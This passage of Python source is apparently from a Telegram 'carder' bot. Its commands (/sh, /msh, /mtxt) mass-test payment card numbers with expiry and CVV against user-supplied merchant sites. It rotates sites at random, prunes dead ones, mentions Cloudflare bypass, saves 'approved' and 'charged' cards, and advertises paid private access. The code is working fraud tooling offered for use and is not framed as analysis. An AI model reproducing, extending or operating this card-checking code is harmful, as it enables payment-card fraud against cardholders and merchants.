    can_access, access_type = await can_use(event.sender_id, event.chat)
    if access_type == "banned":
        return await event.reply(banned_user_message())
    
    if not can_access:
        message, buttons = access_denied_message_with_button()
        return await event.reply(message, buttons=buttons)
    
    try:
        sites = await load_json(SITE_FILE)
        user_sites = sites.get(str(event.sender_id), [])
        
        if not user_sites:
            return await event.reply("❌ 𝙔𝙤𝙪 𝙝𝙖𝙫𝙚𝙣'𝙩 𝙖𝙙𝙙𝙚𝙙 𝙖𝙣𝙮 𝙨𝙞𝙩𝙚𝙨 𝙮𝙚𝙩!")
        
        # Create a text file with all sites
        sites_text = "📋 𝙔𝙤𝙪𝙧 𝙎𝙖𝙫𝙚𝙙 𝙎𝙞𝙩𝙚𝙨:\n\n"
        for idx, site in enumerate(user_sites, 1):
            sites_text += f"{idx}. {site}\n"
        
        sites_text += f"\n📊 𝙏𝙤𝙩𝙖𝙡: {len(user_sites)} 𝙨𝙞𝙩𝙚𝙨"
        
        # Save to temporary file
        filename = f"sites_{event.sender_id}_{int(time.time())}.txt"
        async with aiofiles.open(filename, "w", encoding="utf-8") as f:
            await f.write(sites_text)
        
        await event.reply(
            f"✅ **𝙎𝙞𝙩𝙚𝙨 𝙀𝙭𝙥𝙤𝙧𝙩𝙚𝙙!**\n\n"
            f"📊 **𝙏𝙤𝙩𝙖𝙡 𝙎𝙞𝙩𝙚𝙨:** {len(user_sites)}\n"
            f"📁 **𝘼𝙩𝙩𝙖𝙘𝙝𝙚𝙙 𝙛𝙞𝙡𝙚** 𝙘𝙤𝙣𝙩𝙖𝙞𝙣𝙨 𝙖𝙡𝙡 𝙮𝙤𝙪𝙧 𝙨𝙞𝙩𝙚𝙨.",
            file=filename
        )
        
        # Clean up
        try:
            os.remove(filename)
        except:
            pass
            
    except Exception as e:
        await event.reply(f"❌ 𝙀𝙧𝙧𝙤𝙧: {str(e)}")

@client.on(events.NewMessage(pattern=r'(?i)^[/]msite$'))
async def msite_add(event):
    can_access, access_type = await can_use(event.sender_id, event.chat)
    if access_type == "banned":
        return await event.reply(banned_user_message())
    
    if not can_access:
        message, buttons = access_denied_message_with_button()
        return await event.reply(message, buttons=buttons)
    
    try:
        if not event.reply_to_msg_id:
            return await event.reply("```𝙋𝙡𝙚𝙖𝙨𝙚 𝙧𝙚𝙥𝙡𝙮 𝙩𝙤 𝙖 𝙛𝙞𝙡𝙚 𝙤𝙧 𝙩𝙚𝙭𝙩 𝙢𝙚𝙨𝙨𝙖𝙜𝙚 𝙬𝙞𝙩𝙝 /𝙢𝙨𝙞𝙩𝙚```")
        
        replied_msg = await event.get_reply_message()
        if not replied_msg:
            return await event.reply("```❌ 𝙉𝙤 𝙧𝙚𝙥𝙡𝙞𝙚𝙙 𝙢𝙚𝙨𝙨𝙖𝙜𝙚 𝙛𝙤𝙪𝙣𝙙!```")
        
        loading_msg = await event.reply("🔍 𝙀𝙭𝙩𝙧𝙖𝙘𝙩𝙞𝙣𝙜 𝙐𝙍𝙇𝙨...")
        
        # Check if it's a document file
        if replied_msg.document:
            file_path = await replied_msg.download_media()
            try:
                async with aiofiles.open(file_path, "r", encoding="utf-8", errors="ignore") as f:
                    content = await f.read()
            except Exception as e:
                try:
                    os.remove(file_path)
                except:
                    pass
                await loading_msg.delete()
                return await event.reply(f"❌ 𝙀𝙧𝙧𝙤𝙧 𝙧𝙚𝙖𝙙𝙞𝙣𝙜 𝙛𝙞𝙡𝙚: {str(e)}")
            
            # Clean up file
            try:
                os.remove(file_path)
            except:
                pass
        else:
            # It's a text message
            content = replied_msg.text or replied_msg.raw_text or ""
        
        if not content:
            await loading_msg.delete()
            return await event.reply("❌ 𝙉𝙤 𝙘𝙤𝙣𝙩𝙚𝙣𝙩 𝙛𝙤𝙪𝙣𝙙 𝙞𝙣 𝙩𝙝𝙚 𝙧𝙚𝙥𝙡𝙞𝙚𝙙 𝙢𝙚𝙨𝙨𝙖𝙜𝙚!")
        
        # Extract URLs using the new function
        urls = extract_urls_from_content(content)
        
        if not urls:
            await loading_msg.delete()
            return await event.reply("❌ 𝙉𝙤 𝙫𝙖𝙡𝙞𝙙 𝙐𝙍𝙇𝙨 𝙛𝙤𝙪𝙣𝙙 𝙞𝙣 𝙩𝙝𝙚 𝙘𝙤𝙣𝙩𝙚𝙣𝙩!")
        
        await loading_msg.edit(f"✅ 𝙁𝙤𝙪𝙣𝙙 {len(urls)} 𝙐𝙍𝙇(𝙨)\n\n🔧 𝘼𝙙𝙙𝙞𝙣𝙜 𝙩𝙤 𝙮𝙤𝙪𝙧 𝙙𝙖𝙩𝙖𝙗𝙖𝙨𝙚...")
        
        # Add URLs to user's database
        sites = await load_json(SITE_FILE)
        user_sites = sites.get(str(event.sender_id), [])
        
        added_count = 0
        duplicate_count = 0
        invalid_count = 0
        
        for url in urls:
            # Basic validation
            if not is_valid_url_or_domain(url):
                invalid_count += 1
                continue
            
            # Check if already exists
            if url in user_sites:
                duplicate_count += 1
                continue
            
            user_sites.append(url)
            added_count += 1
        
        # Save updated sites
        sites[str(event.sender_id)] = user_sites
        await save_json(SITE_FILE, sites)
        
        await loading_msg.delete()
        
        result_message = f"""✅ **𝙈𝙖𝙨𝙨 𝙎𝙞𝙩𝙚 𝘼𝙙𝙙 𝘾𝙤𝙢𝙥𝙡𝙚𝙩𝙚!**

📊 **𝙍𝙚𝙨𝙪𝙡𝙩𝙨:**
✅ 𝙉𝙚𝙬 𝙎𝙞𝙩𝙚𝙨 𝘼𝙙𝙙𝙚𝙙: {added_count}
⚠️ 𝘿𝙪𝙥𝙡𝙞𝙘𝙖𝙩𝙚𝙨 𝙎𝙠𝙞𝙥𝙥𝙚𝙙: {duplicate_count}
❌ 𝙄𝙣𝙫𝙖𝙡𝙞𝙙 𝙐𝙍𝙇𝙨: {invalid_count}
📈 𝙏𝙤𝙩𝙖𝙡 𝙎𝙞𝙩𝙚𝙨 𝙉𝙤𝙬: {len(user_sites)}

💡 **𝘾𝙤𝙢𝙢𝙖𝙣𝙙𝙨 𝙩𝙤 𝙪𝙨𝙚:**
`/show` - 𝙑𝙞𝙚𝙬 𝙖𝙡𝙡 𝙮𝙤𝙪𝙧 𝙨𝙞𝙩𝙚𝙨
`/check` - 𝙏𝙚𝙨𝙩 𝙨𝙞𝙩𝙚𝙨 𝙛𝙤𝙧 𝙬𝙤𝙧𝙠𝙞𝙣𝙜 𝙨𝙩𝙖𝙩𝙪𝙨
`/sh` - 𝙎𝙩𝙖𝙧𝙩 𝙘𝙝𝙚𝙘𝙠𝙞𝙣𝙜 𝙘𝙖𝙧𝙙𝙨"""
        
        await event.reply(result_message)
        
    except Exception as e:
        try:
            await loading_msg.delete()
        except:
            pass
        await event.reply(f"❌ 𝙀𝙧𝙧𝙤𝙧: {str(e)}")

@client.on(events.NewMessage(pattern=r'(?i)^[/]sh'))
async def sh(event):
    can_access, access_type = await can_use(event.sender_id, event.chat)
    if access_type == "banned": return await event.reply(banned_user_message())
    if not can_access:
        buttons = [[Button.url("𝙐𝙨𝙚 𝙄𝙣 𝙂𝙧𝙤𝙪𝙥 𝙁𝙧𝙚𝙚", f"https://t.me/BlinkXChat")]]
        return await event.reply("🚫 𝙐𝙣𝙖𝙪𝙩𝙝𝙤𝙧𝙞𝙣𝙚𝙙 𝘼𝙘𝙘𝙚𝙨𝙙!\n\n𝙔𝙤𝙪 𝙘𝙖𝙣 𝙪𝙨𝙚 𝙩𝙝𝙞𝙨 𝙗𝙤𝙩 𝙞𝙣 𝙜𝙧𝙤𝙪𝙥 𝙛𝙤𝙧 𝙛𝙧𝙚𝙚!\n\n𝙁𝙤𝙧 𝙥𝙧𝙞𝙫𝙖𝙩𝙚 𝙖𝙘𝙘𝙚𝙨𝙙, 𝙘𝙤𝙣𝙩𝙖𝙘𝙩 @BlinkCarder", buttons=buttons)
    asyncio.create_task(process_sh_card(event, access_type))

async def process_sh_card(event, access_type):
    card = None
    if event.reply_to_msg_id:
        replied_msg = await event.get_reply_message()
        if replied_msg and replied_msg.text: card = extract_card(replied_msg.text)
        if not card: return await event.reply("𝘾𝙤𝙪𝙡𝙙𝙣'𝙩 𝙚𝙭𝙩𝙧𝙖𝙘𝙩 𝙫𝙖𝙡𝙞𝙙 𝙘𝙖𝙧𝙙 𝙞𝙣𝙛𝙤 𝙛𝙧𝙤𝙢 𝙧𝙚𝙥𝙡𝙞𝙚𝙙 𝙢𝙚𝙨𝙨𝙖𝙜𝙚\n\n𝙁𝙤𝙧𝙢𝙚𝙩 ➜ /𝙨𝙝 4111111111111111|12|2025|123")
    else:
        card = extract_card(event.raw_text)
        if not card: return await event.reply("𝙁𝙤𝙧𝙢𝙚𝙩 ➜ /sh 4111111111111111|12|2025|123\n\n𝙊𝙧 𝙧𝙚𝙥𝙡𝙮 𝙩𝙤 𝙖 𝙢𝙚𝙨𝙨𝙖𝙜𝙚 𝙘𝙤𝙣𝙩𝙖𝙞𝙣𝙞𝙣𝙜 𝙘𝙧𝙚𝙙𝙞𝙩 𝙘𝙖𝙧𝙙 𝙞𝙣𝙛𝙤", parse_mode="markdown")
    
    sites = await load_json(SITE_FILE)
    user_sites = sites.get(str(event.sender_id), [])
    
    if not user_sites:
        return await event.reply("𝙔𝙤𝙪 𝙝𝙖𝙫𝙚𝙣'𝙩 𝙖𝙙𝙙𝙚𝙙 𝙖𝙣𝙮 𝙐𝙍𝙇𝙨. 𝙁𝙞𝙧𝙨𝙩 𝙖𝙙𝙙 𝙪𝙨𝙞𝙣𝙜 /𝙖𝙙𝙙 𝙤𝙧 /𝙢𝙨𝙞𝙩𝙚")
    
    loading_msg = await event.reply("🍳")
    start_time = time.time()
    
    async def animate_loading():
        emojis = ["🍳", "🍳🍳", "🍳🍳🍳", "🍳🍳🍳🍳", "🍳🍳🍳🍳🍳"]
        i = 0
        while True:
            try:
                await loading_msg.edit(emojis[i % 5])
                await asyncio.sleep(0.5)
                i += 1
            except:
                break
    
    loading_task = asyncio.create_task(animate_loading())
    
    try:
        # Use the new retry logic
        res, site_index, used_site = await check_card_random_site(
            card, 
            user_sites.copy(),  # Pass copy to avoid modifying original
            user_id=event.sender_id,
            max_retries=10  # Try up to 5 different sites
        )
        
        loading_task.cancel()
        end_time = time.time()
        elapsed_time = round(end_time - start_time, 2)
        
        brand, bin_type, level, bank, country, flag = await get_bin_info(card.split("|")[0])
        response_text = res.get("Response", "").lower()
        
        if res.get("Response") == "10_SITES_DEAD":
            status_header = "❌ 10 𝙎𝙄𝙏𝙀𝙎 𝘿𝙀𝘼𝘿"
            result_text = f"""❌ **10 𝙎𝙞𝙩𝙚𝙨 𝘿𝙚𝙖𝙙!**

𝗖𝗖 ⇾ `{card}`
𝗦𝘁𝗮𝘁𝘂𝘀 ⇾ your 10 sites returned dead responses
𝗧𝗶𝗺𝗲 ⇾ {elapsed_time} seconds

⚠️ **𝙉𝙚𝙭𝙩 𝙎𝙩𝙚𝙥𝙨:**
1. 𝘼𝙙𝙙 𝙣𝙚𝙬 𝙨𝙞𝙩𝙚𝙨 𝙬𝙞𝙩𝙝 `/add` 𝙤𝙧 `/𝙢𝙨𝙞𝙩𝙚`
2. 𝘾𝙝𝙚𝙘𝙠 𝙨𝙞𝙩𝙚 𝙨𝙩𝙖𝙩𝙪𝙨 𝙬𝙞𝙩𝙝 `/check`
3. 𝙏𝙧𝙮 𝙖𝙜𝙖𝙞𝙣 𝙖𝙛𝙩𝙚𝙧 𝙖𝙙𝙙𝙞𝙣𝙜 𝙬𝙤𝙧𝙠𝙞𝙣𝙜 𝙨𝙞𝙩𝙚𝙨"""
            
            await loading_msg.delete()
            return await event.reply(result_text)
        
        if "cloudflare bypass failed" in response_text:
            status_header = "𝘾𝙇𝙊𝙐𝘿𝙁𝙇𝘼𝙍𝙀 𝙎𝙋𝙊𝙏𝙏𝙀𝘿 ⚠️"
            res["Response"] = "Cloudflare spotted 🤡 change site or try again"
        elif "Thank You " in response_text or "payment successful" in response_text:
            status_header = "𝘾𝙃𝘼𝙍𝙂𝙀𝘿 💎"
            status_result = "Charged"
            await save_approved_card(card, status_result, res.get('Response'), res.get('Gateway'), res.get('Price'))
        elif any(key in response_text for key in ["3DS", "3ds cc", "3D_AUTHENTICATION", "invalid_cvv", "incorrect_cvv", "insufficient_funds", "approved", "success", "invalid_cvc", "incorrect_cvc", "incorrect_zip", "insufficient funds"]):
            status_header = "𝘼𝙋𝙋𝙍𝙊𝙑𝙀𝘿 ✅"
            status_result = "Approved"
            await save_approved_card(card, status_result, res.get('Response'), res.get('Gateway'), res.get('Price'))
        else:
            status_header = "~~ 𝘿𝙀𝘾𝙇𝙄𝙉𝙀𝘿 ~~ ❌"
            status_result = "Declined"
        
        msg = f"""{status_header}

𝗖𝗖 ⇾ `{card}`
𝗚𝗮𝘁𝗲𝙬𝙖𝙮 ⇾ {res.get('Gateway', 'Unknown')}
𝗥𝗲𝘀𝗽𝗼𝗻𝘀𝙚 ⇾ {res.get('Response')}
𝗣𝗿𝗶𝗰𝙚 ⇾ {res.get('Price')} 💸

```𝗕𝗜𝗡 𝗜𝗻𝗳𝗼: {brand} - {bin_type} - {level}
𝗕𝗮𝗻𝗸: {bank}
𝗖𝗼𝘂𝗻𝘁𝗿𝘆: {country} {flag}```

𝗧𝗼𝗼𝙠 {elapsed_time} 𝘀𝗲𝗰𝗼𝗻𝗱𝙨"""
        
        await loading_msg.delete()
        result_msg = await event.reply(msg)
        
        if "Thank You " in response_text or "payment successful" in response_text:
            await pin_charged_message(event, result_msg)
            
    except Exception as e:
        loading_task.cancel()
        await loading_msg.delete()
        await event.reply(f"❌ 𝙀𝙧𝙧𝙤𝙧: {e}")

@client.on(events.NewMessage(pattern=r'(?i)^[/]msh'))
async def msh(event):
    can_access, access_type = await can_use(event.sender_id, event.chat)
    if access_type == "banned": return await event.reply(banned_user_message())
    if not can_access:
        buttons = [[Button.url("𝙐𝙨𝙚 𝙄𝙣 𝙂𝙧𝙤𝙪𝙥 𝙁𝙧𝙚𝙚", f"https://t.me/BlinkXChat")]]
        return await event.reply("🚫 𝙐𝙣𝙖𝙪𝙩𝙝𝙤𝙧𝙞𝙨𝙚𝙙 𝘼𝙘𝙘𝙚𝙨𝙙!\n\n𝙔𝙤𝙪 𝙘𝙖𝙣 𝙪𝙨𝙚 𝙩𝙝𝙞𝙨 𝙗𝙤𝙩 𝙞𝙣 𝙜𝙧𝙤𝙪𝙥 𝙛𝙤𝙧 𝙛𝙧𝙚𝙚!\n\n𝙁𝙤𝙧 𝙥𝙧𝙞𝙫𝙖𝙩𝙚 𝙖𝙘𝙘𝙚𝙨𝙙, 𝙘𝙤𝙣𝙩𝙖𝙘𝙩 @BlinkCarder", buttons=buttons)
    cards = []
    if event.reply_to_msg_id:
        replied_msg = await event.get_reply_message()
        if replied_msg and replied_msg.text: cards = extract_all_cards(replied_msg.text)
        if not cards: return await event.reply("𝘾𝙤𝙪𝙡𝙙𝙣'𝙩 𝙚𝙭𝙩𝙧𝙖𝙘𝙩 𝙫𝙖𝙡𝙞𝙙 𝙘𝙖𝙧𝙙𝙨 𝙛𝙧𝙤𝙢 𝙧𝙚𝙥𝙡𝙞𝙚𝙙 𝙢𝙚𝙨𝙨𝙖𝙜𝙚\n\n𝙁𝙤𝙧𝙢𝙚𝙩. /𝙢𝙨𝙝 4111111111111111|12|2025|123 4111111111111111|12|2025|123")
    else:
        cards = extract_all_cards(event.raw_text)
        if not cards: return await event.reply("𝙁𝙤𝙧𝙢𝙚𝙩. /𝙢𝙨𝙝 4111111111111111|12|2025|123 4111111111111111|12|2025|123 4111111111111111|12|2025|123\n\n𝙊𝙧 𝙧𝙚𝙥𝙡𝙮 𝙩𝙤 𝙖 𝙢𝙚𝙨𝙨𝙖𝙜𝙚 𝙘𝙤𝙣𝙩𝙖𝙞𝙣𝙞𝙣𝙜 𝙢𝙪𝙡𝙩𝙞𝙥𝙡𝙚 𝙘𝙖𝙧𝙙𝙨")
    if len(cards) > 20:
        cards = cards[:20]
        await event.reply(f"``` ⚠️ 𝙊𝙣𝙡𝙮 𝙘𝙝𝙚𝙘𝙠𝙞𝙣𝙜 𝙛𝙞𝙧𝙨𝙩 20 𝙘𝙖𝙧𝙙𝙤 𝙤𝙪𝙩 𝙤𝙛 {len(extract_all_cards(event.raw_text if not event.reply_to_msg_id else replied_msg.text))} 𝙥𝙧𝙤𝙫𝙞𝙙𝙚𝙙. 𝙇𝙞𝙢𝙞𝙩 𝙞𝙨 20 𝙘𝙖𝙧𝙙𝙨 𝙛𝙤𝙧 /𝙢𝙨𝙝.```")
    sites = await load_json(SITE_FILE)
    user_sites = sites.get(str(event.sender_id), [])
    if not user_sites: return await event.reply("𝙔𝙤𝙪𝙧 𝘼𝙧𝙚𝙚 𝙣𝙤𝙩 𝘼𝙙𝙙𝙚𝙙 𝘼𝙣𝙮 𝙐𝙧𝙡 𝙁𝙞𝙧𝙨𝙩 𝘼𝙙𝙙 𝙐𝙧𝙡")
    asyncio.create_task(process_msh_cards(event, cards, user_sites))

async def process_msh_cards(event, cards, sites):
    sent_msg = await event.reply(f"```𝙎𝙤𝙢𝙚𝙩𝙝𝙞𝙣𝙜 𝘽𝙞𝙜 𝘾𝙤𝙤𝙠𝙞𝙣𝙜 🍳 {len(cards)} 𝙏𝙤𝙩𝙖𝙡.```")
    
    batch_size = 10
    for i in range(0, len(cards), batch_size):
        batch = cards[i:i+batch_size]
        tasks = []

        for card in batch:
            # TRUE RANDOM: Select random site for each card
            if sites:
                current_site = random.choice(sites)
                tasks.append(check_card_specific_site(card, current_site, event.sender_id))
            else:
                tasks.append(asyncio.sleep(0.1))  # Placeholder if no sites

        results = await asyncio.gather(*tasks, return_exceptions=True)

        for j, (card, result) in enumerate(zip(batch, results)):
            if isinstance(result, Exception):
                result = {"Response": f"Exception: {str(result)}", "Price": "-", "Gateway": "-"}

            start_time = time.time()
            end_time = time.time()
            elapsed_time = round(end_time - start_time, 2)
            brand, bin_type, level, bank, country, flag = await get_bin_info(card.split("|")[0])
            response_text = result.get("Response", "").lower()
            if "cloudflare bypass failed" in response_text:
                status_header = "𝘾𝙇𝙊𝙐𝘿𝙁𝙇𝘼𝙍𝙀 𝙎𝙋𝙊𝙏𝙏𝙀𝘿 ⚠️"
                result["Response"] = "Cloudflare spotted 🤡 change site or try again"
            elif "Thank You " in response_text or "payment successful" in response_text:
                status_header = "𝘾𝙃𝘼𝙍𝙂𝙀𝘿 💎"
                status_result = "Charged"
                await save_approved_card(card, status_result, result.get('Response'), result.get('Gateway'), result.get('Price'))
            elif any(key in response_text for key in ["3DS", "3ds cc", "3D_AUTHENTICATION", "invalid_cvv", "incorrect_cvv", "insufficient_funds", "approved", "success", "invalid_cvc", "incorrect_cvc", "incorrect_zip", "insufficient funds"]):
                status_header = "𝘼𝙋𝙋𝙍𝙊𝙑𝙀𝘿 ✅"
                status_result = "Approved"
                await save_approved_card(card, status_result, result.get('Response'), result.get('Gateway'), result.get('Price'))
            else:
                status_header = "~~ 𝘿𝙀𝘾𝙇𝙄𝙉𝙀𝘿 ~~ ❌"
                status_result = "Declined"
            card_msg = f"""{status_header}

𝗖𝗖 ⇾ `{card}`
𝗚𝗮𝘁𝗲𝙬𝙖𝙮 ⇾ {result.get('Gateway', 'Unknown')}
𝗥𝗲𝙨𝙥𝙤𝙣𝙨𝙚 ⇾ {result.get('Response')}
𝗣𝗿𝗶𝗰𝗲 ⇾ {result.get('Price')} 💸

```𝗕𝗜𝗡 𝗜𝗻𝗳𝗼: {brand} - {bin_type} - {level}
𝗕𝗮𝗻𝗸: {bank}
𝗖𝗼𝘂𝗻𝘁𝗿𝘆: {country} {flag}```

𝗧𝗼𝗼𝙠 {elapsed_time} 𝘀𝗲𝗰𝗼𝗻𝗱𝙨
"""
            result_msg = await event.reply(card_msg)
            if "Thank You " in response_text or "payment successful" in response_text: await pin_charged_message(event, result_msg)
            await asyncio.sleep(0.1)

    await sent_msg.edit(f"```✅ 𝙈𝙖𝙨𝙨 𝘾𝙝𝙚𝙘𝙠 𝘾𝙤𝙢𝙥𝙡𝙚𝙩𝙚! 𝙋𝙧𝙤𝙘𝙚𝙨𝙨𝙚𝙙 {len(cards)} 𝙘𝙖𝙧𝙙𝙨.```")

@client.on(events.NewMessage(pattern=r'(?i)^[/]mtxt$'))
async def mtxt(event):
    can_access, access_type = await can_use(event.sender_id, event.chat)
    if access_type == "banned": return await event.reply(banned_user_message())
    if not can_access:
        buttons = [[Button.url("𝙐𝙨𝙚 𝙄𝙣 𝙂𝙧𝙤𝙪𝙥 𝙁𝙧𝙚𝙚", f"https://t.me/BlinkXChat")]]
        return await event.reply("🚫 𝙐𝙣𝙖𝙪𝙩𝙝𝙤𝙧𝙞𝙨𝙚𝙙 𝘼𝙘𝙘𝙚𝙨𝙙!\n\n𝙔𝙤𝙪 𝙘𝙖𝙣 𝙪𝙨𝙚 𝙩𝙝𝙞𝙨 𝙗𝙤𝙩 𝙞𝙣 𝙜𝙧𝙤𝙪𝙥 𝙛𝙤𝙧 𝙛𝙧𝙚𝙚!\n\n𝙁𝙤𝙧 𝙥𝙧𝙞𝙫𝙖𝙩𝙚 𝙖𝙘𝙘𝙚𝙨𝙙, 𝙘𝙤𝙣𝙩𝙖𝙘𝙩 @BlinkCarder", buttons=buttons)
    user_id = event.sender_id
    if user_id in ACTIVE_MTXT_PROCESSES: return await event.reply("```𝙔𝙤𝙪𝙧 𝘾𝘾 is 𝙖𝙡𝙧𝙚𝙖𝙙𝙮 𝘾𝙤𝙤𝙠𝙞𝙣𝙜 🍳 𝙬𝙖𝙞𝙩 𝙛𝙤𝙧 𝙘𝙤𝙢𝙥𝙡𝙚𝙩𝙚```")
    
    # Create lock for this user
    if user_id not in MTXT_LOCKS:
        MTXT_LOCKS[user_id] = asyncio.Lock()
    
    async with MTXT_LOCKS[user_id]:
        try:
            if not event.reply_to_msg_id: return await event.reply("```𝙋𝙡𝙚𝙖𝙨𝙚 𝙧𝙚𝙥𝙡𝙮 𝙩𝙤 𝙖 𝙙𝙤𝙘𝙪𝙢𝙚𝙣𝙩 𝙢𝙚𝙨𝙨𝙖𝙜𝙚 𝙬𝙞𝙩𝙝 /𝙢𝙩𝙭𝙩```")
            replied_msg = await event.get_reply_message()
            if not replied_msg or not replied_msg.document: return await event.reply("```𝙋𝙡𝙚𝙖𝙨𝙚 𝙧𝙚𝙥𝙡𝙮 𝙩𝙤 𝙖 𝙙𝙤𝙘𝙪𝙢𝙚𝙣𝙩 𝙢𝙚𝙣𝙩 𝙢𝙚𝙨𝙨𝙖𝙜𝙚 𝙬𝙞𝙩𝙝 /𝙢𝙩𝙭𝙩```")
            file_path = await replied_msg.download_media()
            try:
                async with aiofiles.open(file_path, "r") as f: lines = (await f.read()).splitlines()
                os.remove(file_path)
            except Exception as e:
                try: os.remove(file_path)
                except: pass
                return await event.reply(f"❌ 𝙀𝙧𝙧𝙤𝙧 𝙧𝙚𝙖𝙙𝙞𝙣𝙜 𝙛𝙞𝙡𝙚: {e}")
            cards = [line for line in lines if re.match(r'\d{12,16}\|\d{1,2}\|\d{2,4}\|\d{3,4}', line)]
            if not cards: return await event.reply("𝘼𝙣𝙮 𝙑𝙖𝙡𝙞𝙙 𝘾𝘾 𝙣𝙤𝙩 𝙁𝙤𝙪𝙣𝙙 🥲")
            cc_limit = get_cc_limit(access_type, user_id)
            total_cards_found = len(cards)
            if len(cards) > cc_limit:
                cards = cards[:cc_limit]
                await event.reply(f"""```📝 𝙁𝙤𝙪𝙣𝙙 {total_cards_found} 𝘾𝘾𝙨 𝙞𝙣 𝙛𝙞𝙡𝙚
⚠️ 𝙋𝙧𝙤𝙘𝙚𝙨𝙨𝙞𝙣𝙜 𝙤𝙣𝙡𝙮 𝙛𝙞𝙧𝙨𝙩 {cc_limit} 𝘾𝘾𝙨 (𝙮𝙤𝙪𝙧 𝙡𝙞𝙢𝙞𝙩)
🔥 {len(cards)} 𝘾𝘾𝙨 𝙬𝙞𝙡𝙡 𝙗𝙚 𝙘𝙝𝙚𝙘𝙠𝙚𝙙```""")
            else: await event.reply(f"""```📝 𝙁𝙤𝙪𝙣𝙙 {total_cards_found} 𝙫𝙖𝙡𝙞𝙙 𝘾𝘾𝙨 𝙞𝙣 𝙛𝙞𝙡𝙚
🔥 𝘼𝙡𝙡 {len(cards)} 𝘾𝘾𝙨 𝙬𝙞𝙡𝙡 𝙗𝙚 𝙘𝙝𝙚𝙘𝙠𝙚𝙙```""")
            sites = await load_json(SITE_FILE)
            user_sites = sites.get(str(event.sender_id), [])
            if not user_sites: return await event.reply("𝙎𝙞𝙩𝙚 𝙉𝙤𝙩 𝙁𝙤𝙪𝙣𝙙 𝙄𝙣 𝙔𝙤𝙪𝙧 𝘿𝙗")
            ACTIVE_MTXT_PROCESSES[user_id] = True
            asyncio.create_task(process_mtxt_cards(event, cards, user_sites.copy()))
        except Exception as e:
            ACTIVE_MTXT_PROCESSES.pop(user_id, None)
            await event.reply(f"❌ 𝙀𝙧𝙧𝙤𝙧: {e}")

async def process_mtxt_cards(event, cards, local_sites):
    user_id = event.sender_id
    total = len(cards)
    checked, approved, charged, declined = 0, 0, 0, 0
    status_msg = await event.reply(f"```𝙎𝙤𝙢𝙚𝙩𝙝𝙞𝙣𝙜 𝘽𝙞𝙜 𝘾𝙤𝙤𝙠𝙞𝙣𝙜 🍳```")

    try:
        batch_size = 15
        for i in range(0, len(cards), batch_size):
            if not local_sites:
                await status_msg.edit("❌ **All your sites are dead!**\nPlease add fresh sites using `/add` and try again.")
                break

            batch = cards[i:i+batch_size]
            tasks = []
            task_cards = []

            if user_id not in ACTIVE_MTXT_PROCESSES:
                final_caption = f"""⛔ 𝘾𝙝𝙚𝙘𝙠𝙞𝙣𝙜 𝙎𝙩𝙤𝙥𝙥𝙚𝙙!
𝙏𝙤𝙩𝙖𝙡 𝘾𝙃𝘼𝙍𝙂𝙀 💎 : {charged}
𝙏𝙤𝙩𝙖𝙡 𝘼𝙥𝙥𝙧𝙤𝙫𝙚 🔥 : {approved}
𝙏𝙤𝙩𝙖𝙡 𝘿𝙚𝙘𝙡𝙞𝙣𝙚 ❌ : {declined}
𝙏𝙤𝙩𝙖𝙡 𝘾𝙝𝙚𝙘𝙠𝙚𝙙 ☠️ : {checked}/{total}
"""
                final_buttons = [[Button.inline(f"𝘾𝙃𝘼𝙍𝙂𝙀 ➜ [ {charged} ] 💎", b"none")], [Button.inline(f"𝘼𝙥𝙥𝙧𝙤𝙫𝙚 ➜ [ {approved} ] 🔥", b"none")], [Button.inline(f"𝙎𝙩𝙤𝙥 ➜ [{checked}/{total}] ⛔", b"none")]]
                try: await status_msg.edit(final_caption, buttons=final_buttons)
                except: pass
                return

            for card in batch:
                if user_id not in ACTIVE_MTXT_PROCESSES or not local_sites:
                    break
                
                # FIXED: Check if local_sites is not empty before getting random index
                if local_sites:
                    current_site = random.choice(local_sites)  # Use random.choice instead of manual index
                else:
                    break
                
                tasks.append(check_card_specific_site(card, current_site, user_id))
                task_cards.append((card, current_site))
            
            if not tasks: continue

            results = await asyncio.gather(*tasks, return_exceptions=True)

            for j, (result, (card, site_used)) in enumerate(zip(results, task_cards)):
                if user_id not in ACTIVE_MTXT_PROCESSES: break

                if isinstance(result, Exception):
                    result = {"Response": f"Exception: {str(result)}", "Price": "-", "Gateway": "-"}

                checked += 1
                start_time = time.time()
                end_time = time.time()
                elapsed_time = round(end_time - start_time, 2)
                
                response_text = result.get("Response", "")
                response_text_lower = response_text.lower()

                if is_site_dead(response_text):
                    declined += 1
                    if site_used in local_sites:
                        local_sites.remove(site_used)
                        all_sites_data = await load_json(SITE_FILE)
                        if str(user_id) in all_sites_data and site_used in all_sites_data[str(user_id)]:
                            all_sites_data[str(user_id)].remove(site_used)
                            await save_json(SITE_FILE, all_sites_data)
                    
                    # Check if all sites are now dead
                    if not local_sites:
                        final_caption = f"""⛔ **All sites are dead!**
Please add fresh sites using `/add` and try again.

𝙏𝙤𝙩𝙖𝙡 𝘾𝙃𝘼𝙍𝙂𝙀 💎 : {charged}
𝙏𝙤𝙩𝙖𝙡 𝘼𝙥𝙥𝙧𝙤𝙫𝙚 🔥 : {approved}
𝙏𝙤𝙩𝙖𝙡 𝘿𝙚𝙘𝙡𝙞𝙣𝙚 ❌ : {declined}
𝙏𝙤𝙩𝙖𝙡 𝘾𝙝𝙚𝙘𝙠𝙚𝙙 ☠️ : {checked}/{total}
"""
                        final_buttons = [[Button.inline(f"𝘾𝙃𝘼𝙍𝙂𝙀 ➜ [ {charged} ] 💎", b"none")], [Button.inline(f"𝘼𝙥𝙥𝙧𝙤𝙫𝙚 ➜ [ {approved} ] 🔥", b"none")], [Button.inline(f"𝘿𝙚𝙖𝙙 𝙎𝙞𝙩𝙚𝙨! ➜ [{checked}/{total}] ⛔", b"none")]]
                        try: await status_msg.edit(final_caption, buttons=final_buttons)
                        except: pass
                        ACTIVE_MTXT_PROCESSES.pop(user_id, None)
                        return
                    continue

                if "declined" in response_text_lower:
                    declined += 1
                    continue

                brand, bin_type, level, bank, country, flag = await get_bin_info(card.split("|")[0])
                should_send_message = False

                if "cloudflare bypass failed" in response_text_lower:
                    status_header = "𝘾𝙇𝙊𝙐𝘿𝙁𝙇𝘼𝙍𝙀 𝙎𝙋𝙊𝙏𝙏𝙀𝘿 ⚠️"
                    result["Response"] = "Cloudflare spotted 🤡 change site or try again"
                    checked -= 1
                elif "Thank You " in response_text_lower or "payment successful" in response_text_lower:
                    charged += 1
                    status_header = "𝘾𝙃𝘼𝙍𝙂𝙀𝘿 💎"
                    await save_approved_card(card, "CHARGED", result.get('Response'), result.get('Gateway'), result.get('Price'))
                    should_send_message = True
